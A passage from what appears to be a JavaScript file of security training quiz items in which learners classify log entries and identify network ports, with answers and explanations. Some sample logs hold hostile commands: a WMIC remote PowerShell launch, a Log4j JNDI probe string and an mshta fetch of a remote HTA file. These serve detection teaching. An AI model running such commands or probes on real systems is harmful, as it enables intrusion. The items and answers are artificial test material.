        "Routine single-user browser page refresh",
        "Scheduled internal database replica backup",
        "Valid third-party Stripe payment webhook"
      ],
      answer: "Layer 7 HTTP flood DDoS mitigated at edge",
      why: "48,200 requests/second hitting a resource-intensive search endpoint is an application-layer DDoS flood."
    },
    {
      source: "Sysmon Event ID 1 (ProcessCreate)",
      log: `Image=C:\\Windows\\System32\\wbem\\WMIC.exe | CommandLine=wmic /node:10.10.4.22 process call create "powershell.exe -enc ..."`,
      options: [
        "Remote process execution via WMIC lateral move",
        "Routine Windows System Restore checkpoint job",
        "Scheduled local hard drive defragmentation",
        "Standard Outlook desktop spellcheck launch"
      ],
      answer: "Remote process execution via WMIC lateral move",
      why: "Using 'wmic /node:<IP> process call create' launches encoded PowerShell remotely on another workstation."
    },
    {
      source: "Linux /var/log/syslog",
      log: `Dec 20 06:25:01 web01 CRON[11022]: (root) CMD (test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily ))`,
      options: [
        "Routine Debian daily maintenance cron run",
        "Unauthorized kernel rootkit persistence script",
        "Active outbound interactive reverse shell",
        "Linux kernel panic memory core dump crash"
      ],
      answer: "Routine Debian daily maintenance cron run",
      why: "Standard built-in '/etc/crontab' line that runs daily maintenance scripts at 6:25 AM."
    },
    {
      source: "AWS CloudTrail",
      log: `eventName=GetSecretValue | secretId=prod/stripe/live_api_key | userIdentity.arn=arn:aws:iam::123456789012:role/ecs-payment-task | sourceIPAddress=10.0.12.8`,
      options: [
        "Routine microservice fetching its own API key",
        "External attacker dumping all Secrets Manager",
        "Public S3 storage bucket permission exposure",
        "Unauthorized CloudTrail audit log tampering"
      ],
      answer: "Routine microservice fetching its own API key",
      why: "The production payment ECS task role retrieving its own Stripe secret from an internal private IP is expected behavior."
    },
    {
      source: "Web Access Log",
      log: `45.95.147.20 - - [20/Dec/2026:18:40:12 +0000] "GET / HTTP/1.1" 200 9412 "-" "\${jndi:dns://canary.interact.sh/a}"`,
      options: [
        "Log4j JNDI vulnerability scanning canary probe",
        "Routine Safari mobile browser homepage visit",
        "Valid RSS feed aggregator reader request",
        "Automated CDN edge cache warmup health check"
      ],
      answer: "Log4j JNDI vulnerability scanning canary probe",
      why: "Injecting '${jndi:dns://...}' into the User-Agent header tests whether the server is vulnerable to Log4Shell."
    },
    {
      source: "Windows Security Event Log (ID 4732)",
      log: `EventID=4732 | SubjectUserName=CORP\\helpdesk01 | MemberName=CN=j.doe,CN=Users,DC=corp,DC=local | TargetUserName=Administrators`,
      options: [
        "User added to local Administrators group",
        "Routine network printer queue pause action",
        "Employee adjusting desktop display resolution",
        "Scheduled Windows Time clock synchronization"
      ],
      answer: "User added to local Administrators group",
      why: "Event ID 4732 tracks additions to security-enabled local groups such as 'Administrators'."
    },
    {
      source: "Zeek SMTP Log",
      log: `mailfrom=ceo-urgent@micros0ft-support.com rcptto=payroll@company.com subject="Urgent Wire Transfer" attachment=invoice.iso`,
      options: [
        "Spoofed domain BEC with malicious ISO file",
        "Routine internal payroll approval workflow",
        "Standard monthly SaaS subscription receipt",
        "Automated corporate calendar meeting invite"
      ],
      answer: "Spoofed domain BEC with malicious ISO file",
      why: "Typosquatted sender domain paired with a disk image ('.iso') attachment is high-confidence malware/BEC."
    },
    {
      source: "Linux auditd Log",
      log: `type=SYSCALL msg=audit(1734742001.12:3091): comm="iptables" a0="-F" uid=0`,
      options: [
        "Flushing all host firewall rules (impairing)",
        "Routine authorized SSH public-key logon",
        "Scheduled server disk space capacity check",
        "Standard recursive DNS resolver name lookup"
      ],
      answer: "Flushing all host firewall rules (impairing)",
      why: "Running 'iptables -F' wipes all active Linux firewall rules, exposing previously filtered ports."
    },
    {
      source: "Windows Security Event Log (ID 4624)",
      log: `EventID=4624 | AccountName=d.vance | LogonType=3 | AuthenticationPackageName=NTLM | KeyLength=0 | SourceNetworkAddress=10.10.8.14`,
      options: [
        "Potential Pass-the-Hash NTLM network logon",
        "Routine interactive hardware SmartCard logon",
        "Scheduled Windows Update maintenance reboot",
        "Local workstation desktop screensaver unlock"
      ],
      answer: "Potential Pass-the-Hash NTLM network logon",
      why: "LogonType 3 using NTLM (instead of Kerberos) with KeyLength=0 from a peer workstation is a classic Pass-the-Hash indicator."
    },
    {
      source: "Kubernetes Audit Log",
      log: `verb=create resource=pods/exec namespace=production name=api-pod-7f9a user=admin@company.com command=["/bin/sh"]`,
      options: [
        "Interactive shell opened inside prod container",
        "Routine container liveness HTTP health probe",
        "Automated Docker image pull from registry",
        "Scheduled Horizontal Pod Autoscaler scale-in"
      ],
      answer: "Interactive shell opened inside prod container",
      why: "'pods/exec' launching '/bin/sh' inside a live production container warrants verification to ensure authorized debugging vs. compromise."
    },
    {
      source: "Firewall Traffic Log",
      log: `SRC=10.10.1.25 DST=224.0.0.251 PROTO=UDP SPT=5353 DPT=5353 ACTION=ALLOW BYTES=118`,
      options: [
        "Routine multicast DNS local service discovery",
        "Outbound C2 malware data exfiltration tunnel",
        "Inbound UNION-based SQL Injection web attack",
        "Upstream ISP BGP routing table hijack event"
      ],
      answer: "Routine multicast DNS local service discovery",
      why: "UDP port 5353 to multicast group 224.0.0.251 is standard local mDNS discovery used by macOS/Windows/printers."
    },
    {
      source: "AWS GuardDuty Finding",
      log: `Type: UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS | Principal: arn:aws:sts::123456789012:assumed-role/WebServerRole | RemoteIP: 91.132.44.10`,
      options: [
        "Stolen EC2 IAM role credentials used externally",
        "Routine EC2 instance accessing S3 in-region",
        "Scheduled CloudWatch audit log delivery sync",
        "Automated RDS database snapshot backup job"
      ],
      answer: "Stolen EC2 IAM role credentials used externally",
      why: "Temporary EC2 role credentials should only ever be used from inside AWS; seeing them used from an external IP proves SSRF/credential theft."
    },
    {
      source: "Web Access Log",
      log: `10.0.1.99 - - [20/Dec/2026:16:00:00 +0000] "GET /favicon.ico HTTP/1.1" 200 1150 "https://company.com" "Mozilla/5.0"`,
      options: [
        "Routine browser website favicon icon request",
        "Malicious PHP web shell command execution",
        "Reflected Cross-Site Scripting cookie payload",
        "Automated web directory brute-force scan"
      ],
      answer: "Routine browser website favicon icon request",
      why: "Browsers automatically request '/favicon.ico' when loading any web page."
    },
    {
      source: "Sysmon Event ID 1 (ProcessCreate)",
      log: `Image=C:\\Windows\\System32\\mshta.exe | CommandLine=mshta.exe http://198.51.100`,
      options: [
        "LOLBin execution of remote malicious HTA file",
        "Routine Microsoft Word document file save",
        "Scheduled Windows Defender signature update",
        "Standard PDF network print spooler job"
      ],
      answer: "LOLBin execution of remote malicious HTA file",
      why: "'mshta.exe' fetching and executing a remote '.hta' file over HTTP is a classic Living-off-the-Land malware execution vector."
    },
    {
      source: "Windows Security Event Log (ID 4624)",
      log: `EventID=4624 | AccountName=krbtgt | LogonType=3 | SourceNetworkAddress=10.10.14.99 | WorkstationName=WS-FINANCE-04`,
      options: [
        "Golden Ticket forged Kerberos TGT activity",
        "Routine Domain Controller SYSVOL replication",
        "Scheduled Windows Update cumulative patch check",
        "Standard local hardware SmartCard sign-in"
      ],
      answer: "Golden Ticket forged Kerberos TGT activity",
      why: "The built-in 'krbtgt' service account should never appear authenticating interactively or over the network from a finance workstation."
    }
  ],
   port: [
    {
      prompt: "TCP Port 22 is open on a Linux bastion host. Which service is listening?",
      options: [
        "SSH encrypted remote shell administration",
        "Telnet cleartext remote terminal access",
        "SMTP unauthenticated email relay transfer",
        "DNS recursive domain name resolution"
      ],
      answer: "SSH encrypted remote shell administration",
      why: "TCP 22 is the standard port for encrypted remote administration via SSH."
    },
    {
      prompt: "An external vulnerability scan finds TCP Port 23 open on a legacy network switch. Why is this a critical finding?",
      options: [
        "Telnet transmits credentials in cleartext",
        "HTTPS TLS certificates are expired today",
        "DNS zone transfers are open to everyone",
        "ICMP echo ping packets are blocked here"
      ],
      answer: "Telnet transmits credentials in cleartext",
      why: "Telnet (TCP 23) sends all keystrokes and credentials unencrypted over the wire; replace it with SSH (TCP 22)."
    },
    {
      prompt: "Which port and transport protocol does standard DNS name resolution primarily use for quick client queries?",
      options: [
        "UDP 53 for single-packet name lookups",
        "TCP 443 for encrypted web page traffic",
        "UDP 161 for network device SNMP polling",
        "TCP 25 for outbound SMTP email delivery"
      ],
      answer: "UDP 53 for single-packet name lookups",
      why: "Standard DNS queries use UDP 53 for low-latency single-packet lookups (falling back to TCP 53 for large responses or zone transfers)."
    },
    {
      prompt: "A Windows workstation is exposed directly to the internet on TCP Port 3389. Which remote access protocol is exposed?",
      options: [
        "RDP Windows Remote Desktop Protocol",
        "SMB Windows network file share access",
        "SNMP network infrastructure management",
        "LDAP Active Directory query protocol"
      ],
      answer: "RDP Windows Remote Desktop Protocol",
      why: "TCP 3389 is Microsoft RDP; exposing it directly to the public internet is one of the top initial-access vectors for ransomware."
    },
    {
      prompt: "Your firewall blocks outbound TCP Port 25 from standard employee workstations. What does this prevent?",
      options: [
        "Infected PCs sending direct SMTP spam",
        "Employees browsing public HTTPS websites",
        "Automated Windows NTP clock synchronization",
        "Internal wireless DHCP IP lease renewals"
      ],
      answer: "Infected PCs sending direct SMTP spam",
      why: "TCP 25 is unauthenticated SMTP mail relay; blocking it from user subnets stops spambots."
    },
    {
      prompt: "Which port is used for encrypted web traffic over TLS?",
      options: [
        "TCP 443 for HTTPS encrypted web sessions",
        "TCP 80 for unencrypted HTTP web traffic",
        "UDP 69 for unauthenticated TFTP transfers",
        "TCP 110 for cleartext POP3 mail retrieval"
      ],
      answer: "TCP 443 for HTTPS encrypted web sessions",
      why: "HTTPS runs over TCP 443 using TLS encryption."
    },
    {
      prompt: "An attacker scans your internal subnet for TCP Port 445. What Windows service are they targeting?",
      options: [
        "SMB Server Message Block file sharing",
        "DNS recursive domain name resolution",
        "NTP network clock synchronization sync",
        "Syslog centralized event log collection"
      ],
      answer: "SMB Server Message Block file sharing",
      why: "TCP 445 is SMB over TCP/IP, used for Windows file sharing and frequently targeted for lateral movement."
    },
    {
      prompt: "Which port pair does standard unencrypted FTP use for control commands and active data transfer?",
      options: [
        "TCP 21 Control and TCP 20 Data transfer",
        "TCP 22 SSH and TCP 23 Telnet terminals",
        "UDP 67 DHCP Server and UDP 68 Client",
        "TCP 143 IMAP and TCP 993 IMAPS email"
      ],
      answer: "TCP 21 Control and TCP 20 Data transfer",
      why: "Classic FTP uses TCP 21 for commands and TCP 20 for data, both in cleartext."
    },
    {
      prompt: "If you replace legacy FTP (TCP 21) with SFTP for secure file transfers, which single port needs to be allowed?",
      options: [
        "TCP 22 running SFTP over encrypted SSH",
        "TCP 990 running implicit FTPS over TLS",
        "UDP 69 running trivial file transfers",
        "TCP 445 running Windows SMB file shares"
      ],
      answer: "TCP 22 running SFTP over encrypted SSH",
      why: "SFTP (SSH File Transfer Protocol) runs entirely over SSH on TCP 22."
    },
    {
      prompt: "UDP Port 123 is permitted outbound from your domain controllers. Which essential infrastructure protocol uses UDP 123?",
      options: [
        "NTP Network Time Protocol clock sync",
        "SNMP Simple Network Management polling",
        "TFTP Trivial File Transfer boot images",
        "RADIUS centralized network auth server"
      ],
      answer: "NTP Network Time Protocol clock sync",
      why: "NTP (UDP 123) keeps system clocks synchronized, which is critical for Kerberos authentication and accurate SIEM log timestamps."
    },
    {
      prompt: "A network engineer uses UDP Port 161 to poll CPU and interface metrics from routers. Which protocol is this?",
      options: [
        "SNMP Simple Network Management Protocol",
        "LDAP Lightweight Directory Access queries",
        "RDP Windows Remote Desktop graphical view",
        "Kerberos Active Directory ticket service"
      ],
      answer: "SNMP Simple Network Management Protocol",
      why: "SNMP agents listen on UDP 161 (and send asynchronous traps to UDP 162)."
    },
    {
      prompt: "Why should SNMPv1 and SNMPv2c on UDP 161 be replaced with SNMPv3?",
      options: [
        "SNMPv1/v2c send community strings cleartext",
        "SNMPv1 only functions over IPv6 networks",
        "SNMPv2c requires inbound TCP port 443",
        "SNMPv1 disables dynamic BGP routing tables"
      ],
      answer: "SNMPv1/v2c send community strings cleartext",
      why: "SNMPv3 adds authentication and AES encryption instead of cleartext 'public'/'private' community strings."
    },
    {
      prompt: "Which port is used for encrypted LDAP directory queries (LDAPS)?",
      options: [
        "TCP 636 for encrypted LDAPS over TLS",
        "TCP 389 for standard cleartext LDAP",
        "TCP 88 for Kerberos ticket requests",
        "TCP 135 for Windows RPC endpoint mapper"
      ],
      answer: "TCP 636 for encrypted LDAPS over TLS",
      why: "Standard LDAP uses TCP 389, while LDAPS (LDAP over TLS) uses TCP 636."
    },
    {
      prompt: "Active Directory clients communicate with Domain Controllers on TCP/UDP Port 88. Which authentication protocol uses port 88?",
      options: [
        "Kerberos ticket authentication service",
        "RADIUS UDP network access accounting",
        "TACACS+ Cisco device AAA management",
        "NTLM legacy challenge-response auth"
      ],
      answer: "Kerberos ticket authentication service",
      why: "Port 88 is Kerberos ticket authentication in Active Directory environments."
    },
    {
      prompt: "Which two UDP ports handle automatic IP address assignment via DHCP?",
      options: [
        "UDP 67 Server and UDP 68 Client leases",
        "UDP 53 DNS and UDP 123 NTP clock sync",
        "UDP 161 SNMP Poll and UDP 162 Traps",
        "UDP 500 IKE and UDP 4500 IPsec NAT-T"
      ],
      answer: "UDP 67 Server and UDP 68 Client leases",
      why: "DHCP servers listen on UDP 67 and clients receive broadcasts on UDP 68."
    },
    {
      prompt: "A server is listening on TCP Port 1433. Which database engine is running?",
      options: [
        "Microsoft SQL Server (MSSQL) database",
        "MySQL or MariaDB relational database",
        "PostgreSQL open-source SQL database",
        "MongoDB document-oriented NoSQL store"
      ],
      answer: "Microsoft SQL Server (MSSQL) database",
      why: "TCP 1433 is the default database engine port for Microsoft SQL Server."
    },
    {
      prompt: "Which default TCP port does MySQL / MariaDB use?",
      options: [
        "TCP 3306 for MySQL and MariaDB servers",
        "TCP 5432 for PostgreSQL database nodes",
        "TCP 1521 for Oracle Database listeners",
        "TCP 6379 for Redis in-memory key cache"
      ],
      answer: "TCP 3306 for MySQL and MariaDB servers",
      why: "MySQL and MariaDB listen on TCP 3306 by default."
    },
    {
      prompt: "You see internal application traffic connecting to TCP Port 5432. Which database is it?",
      options: [
        "PostgreSQL relational database engine",
        "Oracle Database TNS listener service",
        "Microsoft SQL Server database engine",
        "Redis high-speed in-memory data store"
      ],
      answer: "PostgreSQL relational database engine",
      why: "TCP 5432 is the standard port for PostgreSQL."
    },
    {
      prompt: "An attacker discovers an unauthenticated Redis cache exposed to the internet on TCP Port 6379. What is the immediate risk?",
      options: [
        "Data theft and RCE via config file writes",
        "Expired browser TLS certificate warnings",
        "Volumetric DNS amplification reflection",
        "Local subnet DHCP lease pool starvation"
      ],
      answer: "Data theft and RCE via config file writes",
      why: "Redis (TCP 6379) has no authentication enabled by default in older setups and should never be internet-exposed."
    },
    {
      prompt: "Which port is the default for MongoDB database instances?",
      options: [
        "TCP 27017 for MongoDB database clusters",
        "TCP 9200 for Elasticsearch REST HTTP API",
        "TCP 3306 for MySQL relational databases",
        "TCP 8080 for alternate HTTP web proxies"
      ],
      answer: "TCP 27017 for MongoDB database clusters",
      why: "MongoDB listens on TCP 27017 by default."
    },
    {
      prompt: "A security scan finds Elasticsearch listening without authentication on TCP Port 9200. Why is this urgent?",
      options: [
        "Anyone can query or wipe logs via REST API",
        "It blocks outbound corporate SMTP emails",
        "It disables local SSH authorized_keys",
        "It triggers Layer 2 ARP broadcast loops"
      ],
      answer: "Anyone can query or wipe logs via REST API",
      why: "Elasticsearch exposes its HTTP JSON API on TCP 9200."
    },
    {
      prompt: "Which port does standard unencrypted Syslog forwarding use?",
      options: [
        "UDP 514 for standard cleartext Syslog",
        "TCP 443 for encrypted HTTPS web traffic",
        "UDP 69 for trivial TFTP file transfers",
        "TCP 22 for encrypted SSH remote shells"
      ],
      answer: "UDP 514 for standard cleartext Syslog",
      why: "Traditional Syslog sends log messages over UDP 514 (whereas TLS-encrypted Syslog typically uses TCP 6514)."
    },
    {
      prompt: "TFTP (Trivial File Transfer Protocol) uses UDP Port 69 to push boot images to VoIP phones and switches. Why is TFTP risky on untrusted networks?",
      options: [
        "It lacks authentication and encryption",
        "It requires heavy AES-256 CPU overhead",
        "It blocks recursive DNS name resolution",
        "It only operates over encrypted HTTPS"
      ],
      answer: "It lacks authentication and encryption",
      why: "TFTP (UDP 69) has no username/password prompt, so anyone who can reach the port can read or write files."
    },
    {
      prompt: "Which port is used for encrypted email retrieval via IMAPS?",
      options: [
        "TCP 993 for encrypted IMAPS over TLS",
        "TCP 143 for unencrypted IMAP retrieval",
        "TCP 110 for cleartext POP3 mail access",
        "TCP 25 for unauthenticated SMTP relay"
      ],
      answer: "TCP 993 for encrypted IMAPS over TLS",
      why: "Standard IMAP is TCP 143; encrypted IMAPS over TLS is TCP 993."
    },
    {
      prompt: "Which port is used for encrypted POP3S email retrieval?",
      options: [
        "TCP 995 for encrypted POP3S over TLS",
        "TCP 110 for cleartext POP3 mail access",
        "TCP 587 for STARTTLS email submission",
        "TCP 465 for implicit SMTPS submission"
      ],
      answer: "TCP 995 for encrypted POP3S over TLS",
      why: "Unencrypted POP3 uses TCP 110, while encrypted POP3S uses TCP 995."
    },
    {
      prompt: "Modern email clients submit authenticated outbound mail using STARTTLS on which port?",
      options: [
        "TCP 587 for authenticated STARTTLS mail",
        "TCP 23 for cleartext Telnet terminals",
        "UDP 53 for recursive DNS name queries",
        "TCP 139 for legacy NetBIOS sessions"
      ],
      answer: "TCP 587 for authenticated STARTTLS mail",
      why: "TCP 587 is the standard authenticated mail submission port."
    },
    {
      prompt: "An IPsec site-to-site VPN tunnel negotiates keys and traverses NAT firewalls using which two UDP ports?",
      options: [
        "UDP 500 IKE and UDP 4500 IPsec NAT-T",
        "UDP 67 DHCP Server and UDP 68 Client",
        "UDP 161 SNMP Poll and UDP 162 Traps",
        "UDP 137 NetBIOS Name and UDP 138 DGM"
      ],
      answer: "UDP 500 IKE and UDP 4500 IPsec NAT-T",
      why: "ISAKMP/IKE key exchange uses UDP 500, and IPsec NAT-Traversal encapsulates traffic over UDP 4500."
    },
    {
      prompt: "Which protocol uses TCP Port 49 for centralized network device AAA (Authentication, Authorization, Accounting)?",
      options: [
        "TACACS+ encrypted device AAA protocol",
        "RADIUS UDP network access protocol",
        "Kerberos Active Directory ticket auth",
        "LDAP directory query lookup protocol"
      ],
      answer: "TACACS+ encrypted device AAA protocol",
      why: "Cisco's TACACS+ uses TCP 49 and encrypts the entire payload, unlike RADIUS (which uses UDP 1812/1813)."
    },
    {
      prompt: "Which UDP ports are standard for RADIUS authentication and accounting?",
      options: [
        "UDP 1812 Auth and UDP 1813 Accounting",
        "UDP 500 IKE and UDP 4500 IPsec NAT-T",
        "UDP 67 DHCP Server and UDP 68 Client",
        "UDP 514 Syslog and UDP 515 LPD Print"
      ],
      answer: "UDP 1812 Auth and UDP 1813 Accounting",
      why: "Modern RADIUS uses UDP 1812 for authentication and UDP 1813 for accounting."
    },
    {
      prompt: "A Docker daemon API is accidentally exposed without TLS on TCP Port 2375. What can an external attacker immediately do?",
      options: [
        "Launch privileged container for host root",
        "View only public Docker Hub image tags",
        "Reset the server motherboard BIOS clock",
        "Block inbound ICMP echo ping responses"
      ],
      answer: "Launch privileged container for host root",
      why: "TCP 2375 is the unencrypted Docker REST API (2376 is TLS), so exposing it gives instant root access."
    },
    {
      prompt: "Which TCP port does the Kubernetes API server (`kube-apiserver`) listen on by default?",
      options: [
        "TCP 6443 for Kubernetes control plane API",
        "TCP 3389 for Windows Remote Desktop RDP",
        "TCP 21 for unencrypted FTP control commands",
        "TCP 1433 for Microsoft SQL Server engine"
      ],
      answer: "TCP 6443 for Kubernetes control plane API",
      why: "Kubernetes clusters expose their HTTPS control-plane API on TCP 6443."
    },
    {
      prompt: "A penetration tester scans for TCP Port 5985 and 5986 on Windows servers. Which remote management protocol is this?",
      options: [
        "WinRM PowerShell remote management",
        "VNC graphical remote screen sharing",
        "Apple AirPlay local media streaming",
        "NFS Linux network file system mount"
      ],
      answer: "WinRM PowerShell remote management",
      why: "WinRM listens on TCP 5985 (HTTP) and TCP 5986 (HTTPS) for remote PowerShell administration."
    },
    {
      prompt: "Which TCP port range is commonly associated with VNC (Virtual Network Computing) remote screen sharing?",
      options: [
        "TCP 5900 and above for VNC displays",
        "TCP 20 to 21 for classic FTP transfers",
        "TCP 80 to 81 for plain HTTP web servers",
        "TCP 443 to 444 for encrypted HTTPS web"
      ],
      answer: "TCP 5900 and above for VNC displays",
      why: "VNC displays start at TCP 5900 (display :0), 5901 (:1), etc."
    },
    {
      prompt: "Why do security teams block legacy NetBIOS ports (UDP 137-138, TCP 139) on modern networks?",
      options: [
        "They enable NBNS spoofing and hash relay",
        "They encrypt packets with slow ciphers",
        "They conflict with HTTPS TCP port 443",
        "They disable enterprise Wi-Fi roaming"
      ],
      answer: "They enable NBNS spoofing and hash relay",
      why: "NetBIOS over TCP/IP (ports 137-139) is a legacy broadcast protocol abused by tools like Responder."
    },
    {
      prompt: "Which port does Microsoft RPC Endpoint Mapper use to coordinate dynamic RPC services in Active Directory?",
      options: [
        "TCP 135 for Windows RPC Endpoint Mapper",
        "TCP 22 for encrypted SSH remote shells",
        "UDP 53 for recursive DNS name lookups",
        "TCP 8080 for alternate HTTP web proxies"
      ],
      answer: "TCP 135 for Windows RPC Endpoint Mapper",
      why: "TCP 135 is the Windows RPC Endpoint Mapper used by DCOM, WMI, and AD replication."
    },
    {
      prompt: "A web developer runs a local staging proxy or Tomcat server on TCP Port 8080. Is TCP 8080 encrypted by default?",
      options: [
        "No because 8080 defaults to plain HTTP",
        "Yes because 8080 enforces TLS 1.3 always",
        "Yes because 8080 wraps traffic in IPsec",
        "Only when accessed from Linux browsers"
      ],
      answer: "No because 8080 defaults to plain HTTP",
      why: "TCP 8080 and 8000 are alternate HTTP ports and carry cleartext traffic unless wrapped in TLS."
    },
    {
      prompt: "Which protocol uses TCP Port 179 to exchange routing tables between internet autonomous systems?",
      options: [
        "BGP Border Gateway routing protocol",
        "OSPF internal link-state routing protocol",
        "RIP legacy distance-vector routing",
        "DHCP dynamic host IP lease protocol"
      ],
      answer: "BGP Border Gateway routing protocol",
      why: "BGP peers communicate over TCP 179 to advertise IP prefixes across the internet."
    },
    {
      prompt: "Which port does Network File System (NFSv4) use for Linux/Unix file sharing?",
      options: [
        "TCP 2049 for NFSv4 network file shares",
        "TCP 445 for Windows SMB file sharing",
        "TCP 3389 for Windows Remote Desktop RDP",
        "UDP 161 for SNMP network device polling"
      ],
      answer: "TCP 2049 for NFSv4 network file shares",
      why: "NFS runs on port 2049 (TCP/UDP)."
    },
    {
      prompt: "An attacker discovers TCP Port 111 (`rpcbind` / `portmapper`) open on a Linux server. What information does it leak?",
      options: [
        "Directory of running RPC services and ports",
        "The root account's plaintext SSH password",
        "Active wireless WPA3 pre-shared keys",
        "Cloud AWS IAM secret access credentials"
      ],
      answer: "Directory of running RPC services and ports",
      why: "Portmapper (TCP/UDP 111) maps RPC program numbers to ports, aiding service enumeration."
    },
    {
      prompt: "Which port is standard for SIP (Session Initiation Protocol) VoIP call signaling without encryption?",
      options: [
        "UDP or TCP 5060 for unencrypted SIP",
        "TCP 443 for encrypted HTTPS web sessions",
        "UDP 123 for NTP network clock sync",
        "TCP 22 for encrypted SSH remote shells"
      ],
      answer: "UDP or TCP 5060 for unencrypted SIP",
      why: "Unencrypted SIP uses port 5060, while TLS-encrypted SIPS uses TCP 5061."
    },
    {
      prompt: "A security analyst sees outbound traffic to TCP Port 6667-6669 from an infected workstation. Which legacy protocol often used by botnet C2 channels runs on 6667?",
      options: [
        "IRC Internet Relay Chat messaging",
        "HTTPS encrypted web browser traffic",
        "SSH encrypted remote shell sessions",
        "RDP Windows Remote Desktop connections"
      ],
      answer: "IRC Internet Relay Chat messaging",
      why: "TCP 6667 is standard IRC, historically used by botnets for command-and-control."
    },
    {
      prompt: "Which port does DNS over TLS (DoT) use to encrypt DNS queries?",
      options: [
        "TCP 853 for dedicated DNS over TLS",
        "UDP 53 for standard unencrypted DNS",
        "TCP 80 for cleartext HTTP web requests",
        "UDP 69 for unauthenticated TFTP files"
      ],
      answer: "TCP 853 for dedicated DNS over TLS",
      why: "DNS over TLS (DoT) runs on dedicated port TCP 853 (whereas DNS over HTTPS uses TCP 443)."
    },
    {
      prompt: "Which port is the default for SOCKS5 proxy servers?",
      options: [
        "TCP 1080 for SOCKS5 proxy tunneling",
        "TCP 25 for unauthenticated SMTP mail",
        "UDP 53 for recursive DNS name queries",
        "TCP 389 for standard cleartext LDAP"
      ],
      answer: "TCP 1080 for SOCKS5 proxy tunneling",
      why: "SOCKS proxies default to TCP 1080, which is frequently seen when attackers set up pivot tunnels."
    },
    {
      prompt: "A Splunk Universal Forwarder sends logs to a Splunk Indexer on which default TCP port?",
      options: [
        "TCP 9997 for Splunk log indexing traffic",
        "TCP 21 for classic FTP control commands",
        "UDP 123 for NTP network clock sync",
        "TCP 110 for cleartext POP3 email access"
      ],
      answer: "TCP 9997 for Splunk log indexing traffic",
      why: "Splunk receiving/indexing defaults to TCP 9997 (and Splunk Web defaults to TCP 8000)."
    },
    {
      prompt: "Which port is the default for Grafana monitoring dashboards?",
      options: [
        "TCP 3000 for Grafana web dashboards",
        "TCP 22 for encrypted SSH remote shells",
        "UDP 161 for SNMP network device polling",
        "TCP 636 for encrypted LDAPS directory"
      ],
      answer: "TCP 3000 for Grafana web dashboards",
      why: "Grafana's web interface listens on TCP 3000 by default."
    },
    {
      prompt: "An exposed Jenkins CI/CD server on TCP Port 8080 without authentication allows anyone to open the Script Console. What is the impact?",
      options: [
        "Immediate RCE on build server via Groovy",
        "Read-only frontend CSS theme adjustments",
        "Automatic DNSSEC zone key rotation",
        "Harmless local loopback ICMP ping test"
      ],
      answer: "Immediate RCE on build server via Groovy",
      why: "Jenkins' Groovy Script Console executes arbitrary OS commands on the underlying server."
    },
    {
      prompt: "Which protocol uses UDP Port 5353 for zero-configuration local hostname discovery (Bonjour / Avahi)?",
      options: [
        "mDNS Multicast local name discovery",
        "BGP internet autonomous system routing",
        "TACACS+ Cisco device AAA management",
        "SFTP encrypted SSH file transfer"
      ],
      answer: "mDNS Multicast local name discovery",
      why: "mDNS operates on UDP 5353 using multicast address 224.0.0.251."
    },
    {
      prompt: "Which port is used for Oracle Database TNS Listener connections by default?",
      options: [
        "TCP 1521 for Oracle Database listeners",
        "TCP 3306 for MySQL relational servers",
        "TCP 5432 for PostgreSQL database nodes",
        "TCP 27017 for MongoDB NoSQL clusters"
      ],
      answer: "TCP 1521 for Oracle Database listeners",
      why: "Oracle Database listens on TCP 1521 by default."
    },
    {
      prompt: "A network firewall rule states: `ALLOW TCP ANY -> DMZ_WEB_VIP:443`. Is this a standard rule for a public web server?",
      options: [
        "Yes because public sites accept HTTPS 443",
        "No because port 443 must stay blocked",
        "No because public websites use UDP 53",
        "No because TCP 443 is only for printers"
      ],
      answer: "Yes because public sites accept HTTPS 443",
      why: "Allowing inbound TCP 443 to a DMZ web server is standard practice for hosting public HTTPS sites."
    },
    {
      prompt: "Which port does PPTP (an outdated, cryptographically broken VPN protocol) use?",
      options: [
        "TCP 1723 for legacy PPTP VPN tunnels",
        "TCP 443 for SSL/TLS encrypted web VPN",
        "UDP 51820 for modern WireGuard tunnels",
        "TCP 22 for encrypted SSH port tunnels"
      ],
      answer: "TCP 1723 for legacy PPTP VPN tunnels",
      why: "PPTP uses TCP 1723 and GRE; it suffers from severe MS-CHAPv2 vulnerabilities and should be replaced by WireGuard (UDP 51820) or IPsec."
    }
       ,{
      prompt: "Which UDP port does WireGuard modern VPN tunneling use by default?",
      options: [
        "UDP 51820 for WireGuard encrypted tunnels",
        "TCP 1723 for legacy PPTP VPN connections",
        "TCP 23 for cleartext Telnet remote shells",
        "UDP 69 for unauthenticated TFTP transfers"
      ],
      answer: "UDP 51820 for WireGuard encrypted tunnels",
      why: "WireGuard listens on UDP 51820 by default and stays silent unless packets carry a valid cryptographic handshake."
    },
    {
      prompt: "An internal IoT device is making outbound connections on TCP Port 1883. Which lightweight messaging protocol uses port 1883?",
      options: [
        "MQTT unencrypted IoT sensor messaging",
        "HTTPS encrypted web browser sessions",
        "SSH encrypted remote shell administration",
        "Kerberos Active Directory ticket service"
      ],
      answer: "MQTT unencrypted IoT sensor messaging",
      why: "IoT sensors commonly use MQTT on TCP 1883 (cleartext) or TCP 8883 (MQTT over TLS)."
    },
    {
      prompt: "Which port secures MQTT IoT messaging with TLS encryption?",
      options: [
        "TCP 8883 for encrypted MQTT over TLS",
        "TCP 1883 for cleartext MQTT telemetry",
        "TCP 80 for unencrypted HTTP web traffic",
        "UDP 161 for network device SNMP polling"
      ],
      answer: "TCP 8883 for encrypted MQTT over TLS",
      why: "TCP 8883 is the IANA-assigned port for MQTT over TLS."
    },
    {
      prompt: "A Linux server has TCP Port 514 open instead of UDP 514. Which reliable log transport typically uses TCP 514 or TCP 6514?",
      options: [
        "Syslog reliable log transport over TCP",
        "Anonymous cleartext FTP file downloads",
        "DHCP dynamic host IP lease broadcasting",
        "NTP network clock synchronization sync"
      ],
      answer: "Syslog reliable log transport over TCP",
      why: "Syslog over TCP (514) or TLS (6514) guarantees ordered log delivery without dropping packets like UDP."
    },
    {
      prompt: "Which port is the default for Apache Kafka message brokers?",
      options: [
        "TCP 9092 for Apache Kafka event brokers",
        "TCP 443 for encrypted HTTPS web traffic",
        "UDP 53 for recursive DNS name lookups",
        "TCP 22 for encrypted SSH remote shells"
      ],
      answer: "TCP 9092 for Apache Kafka event brokers",
      why: "Apache Kafka brokers listen on TCP 9092 by default."
    },
    {
      prompt: "A penetration tester finds TCP Port 873 open on a backup server. Which file synchronization daemon uses port 873?",
      options: [
        "rsync file synchronization daemon service",
        "Telnet cleartext remote terminal access",
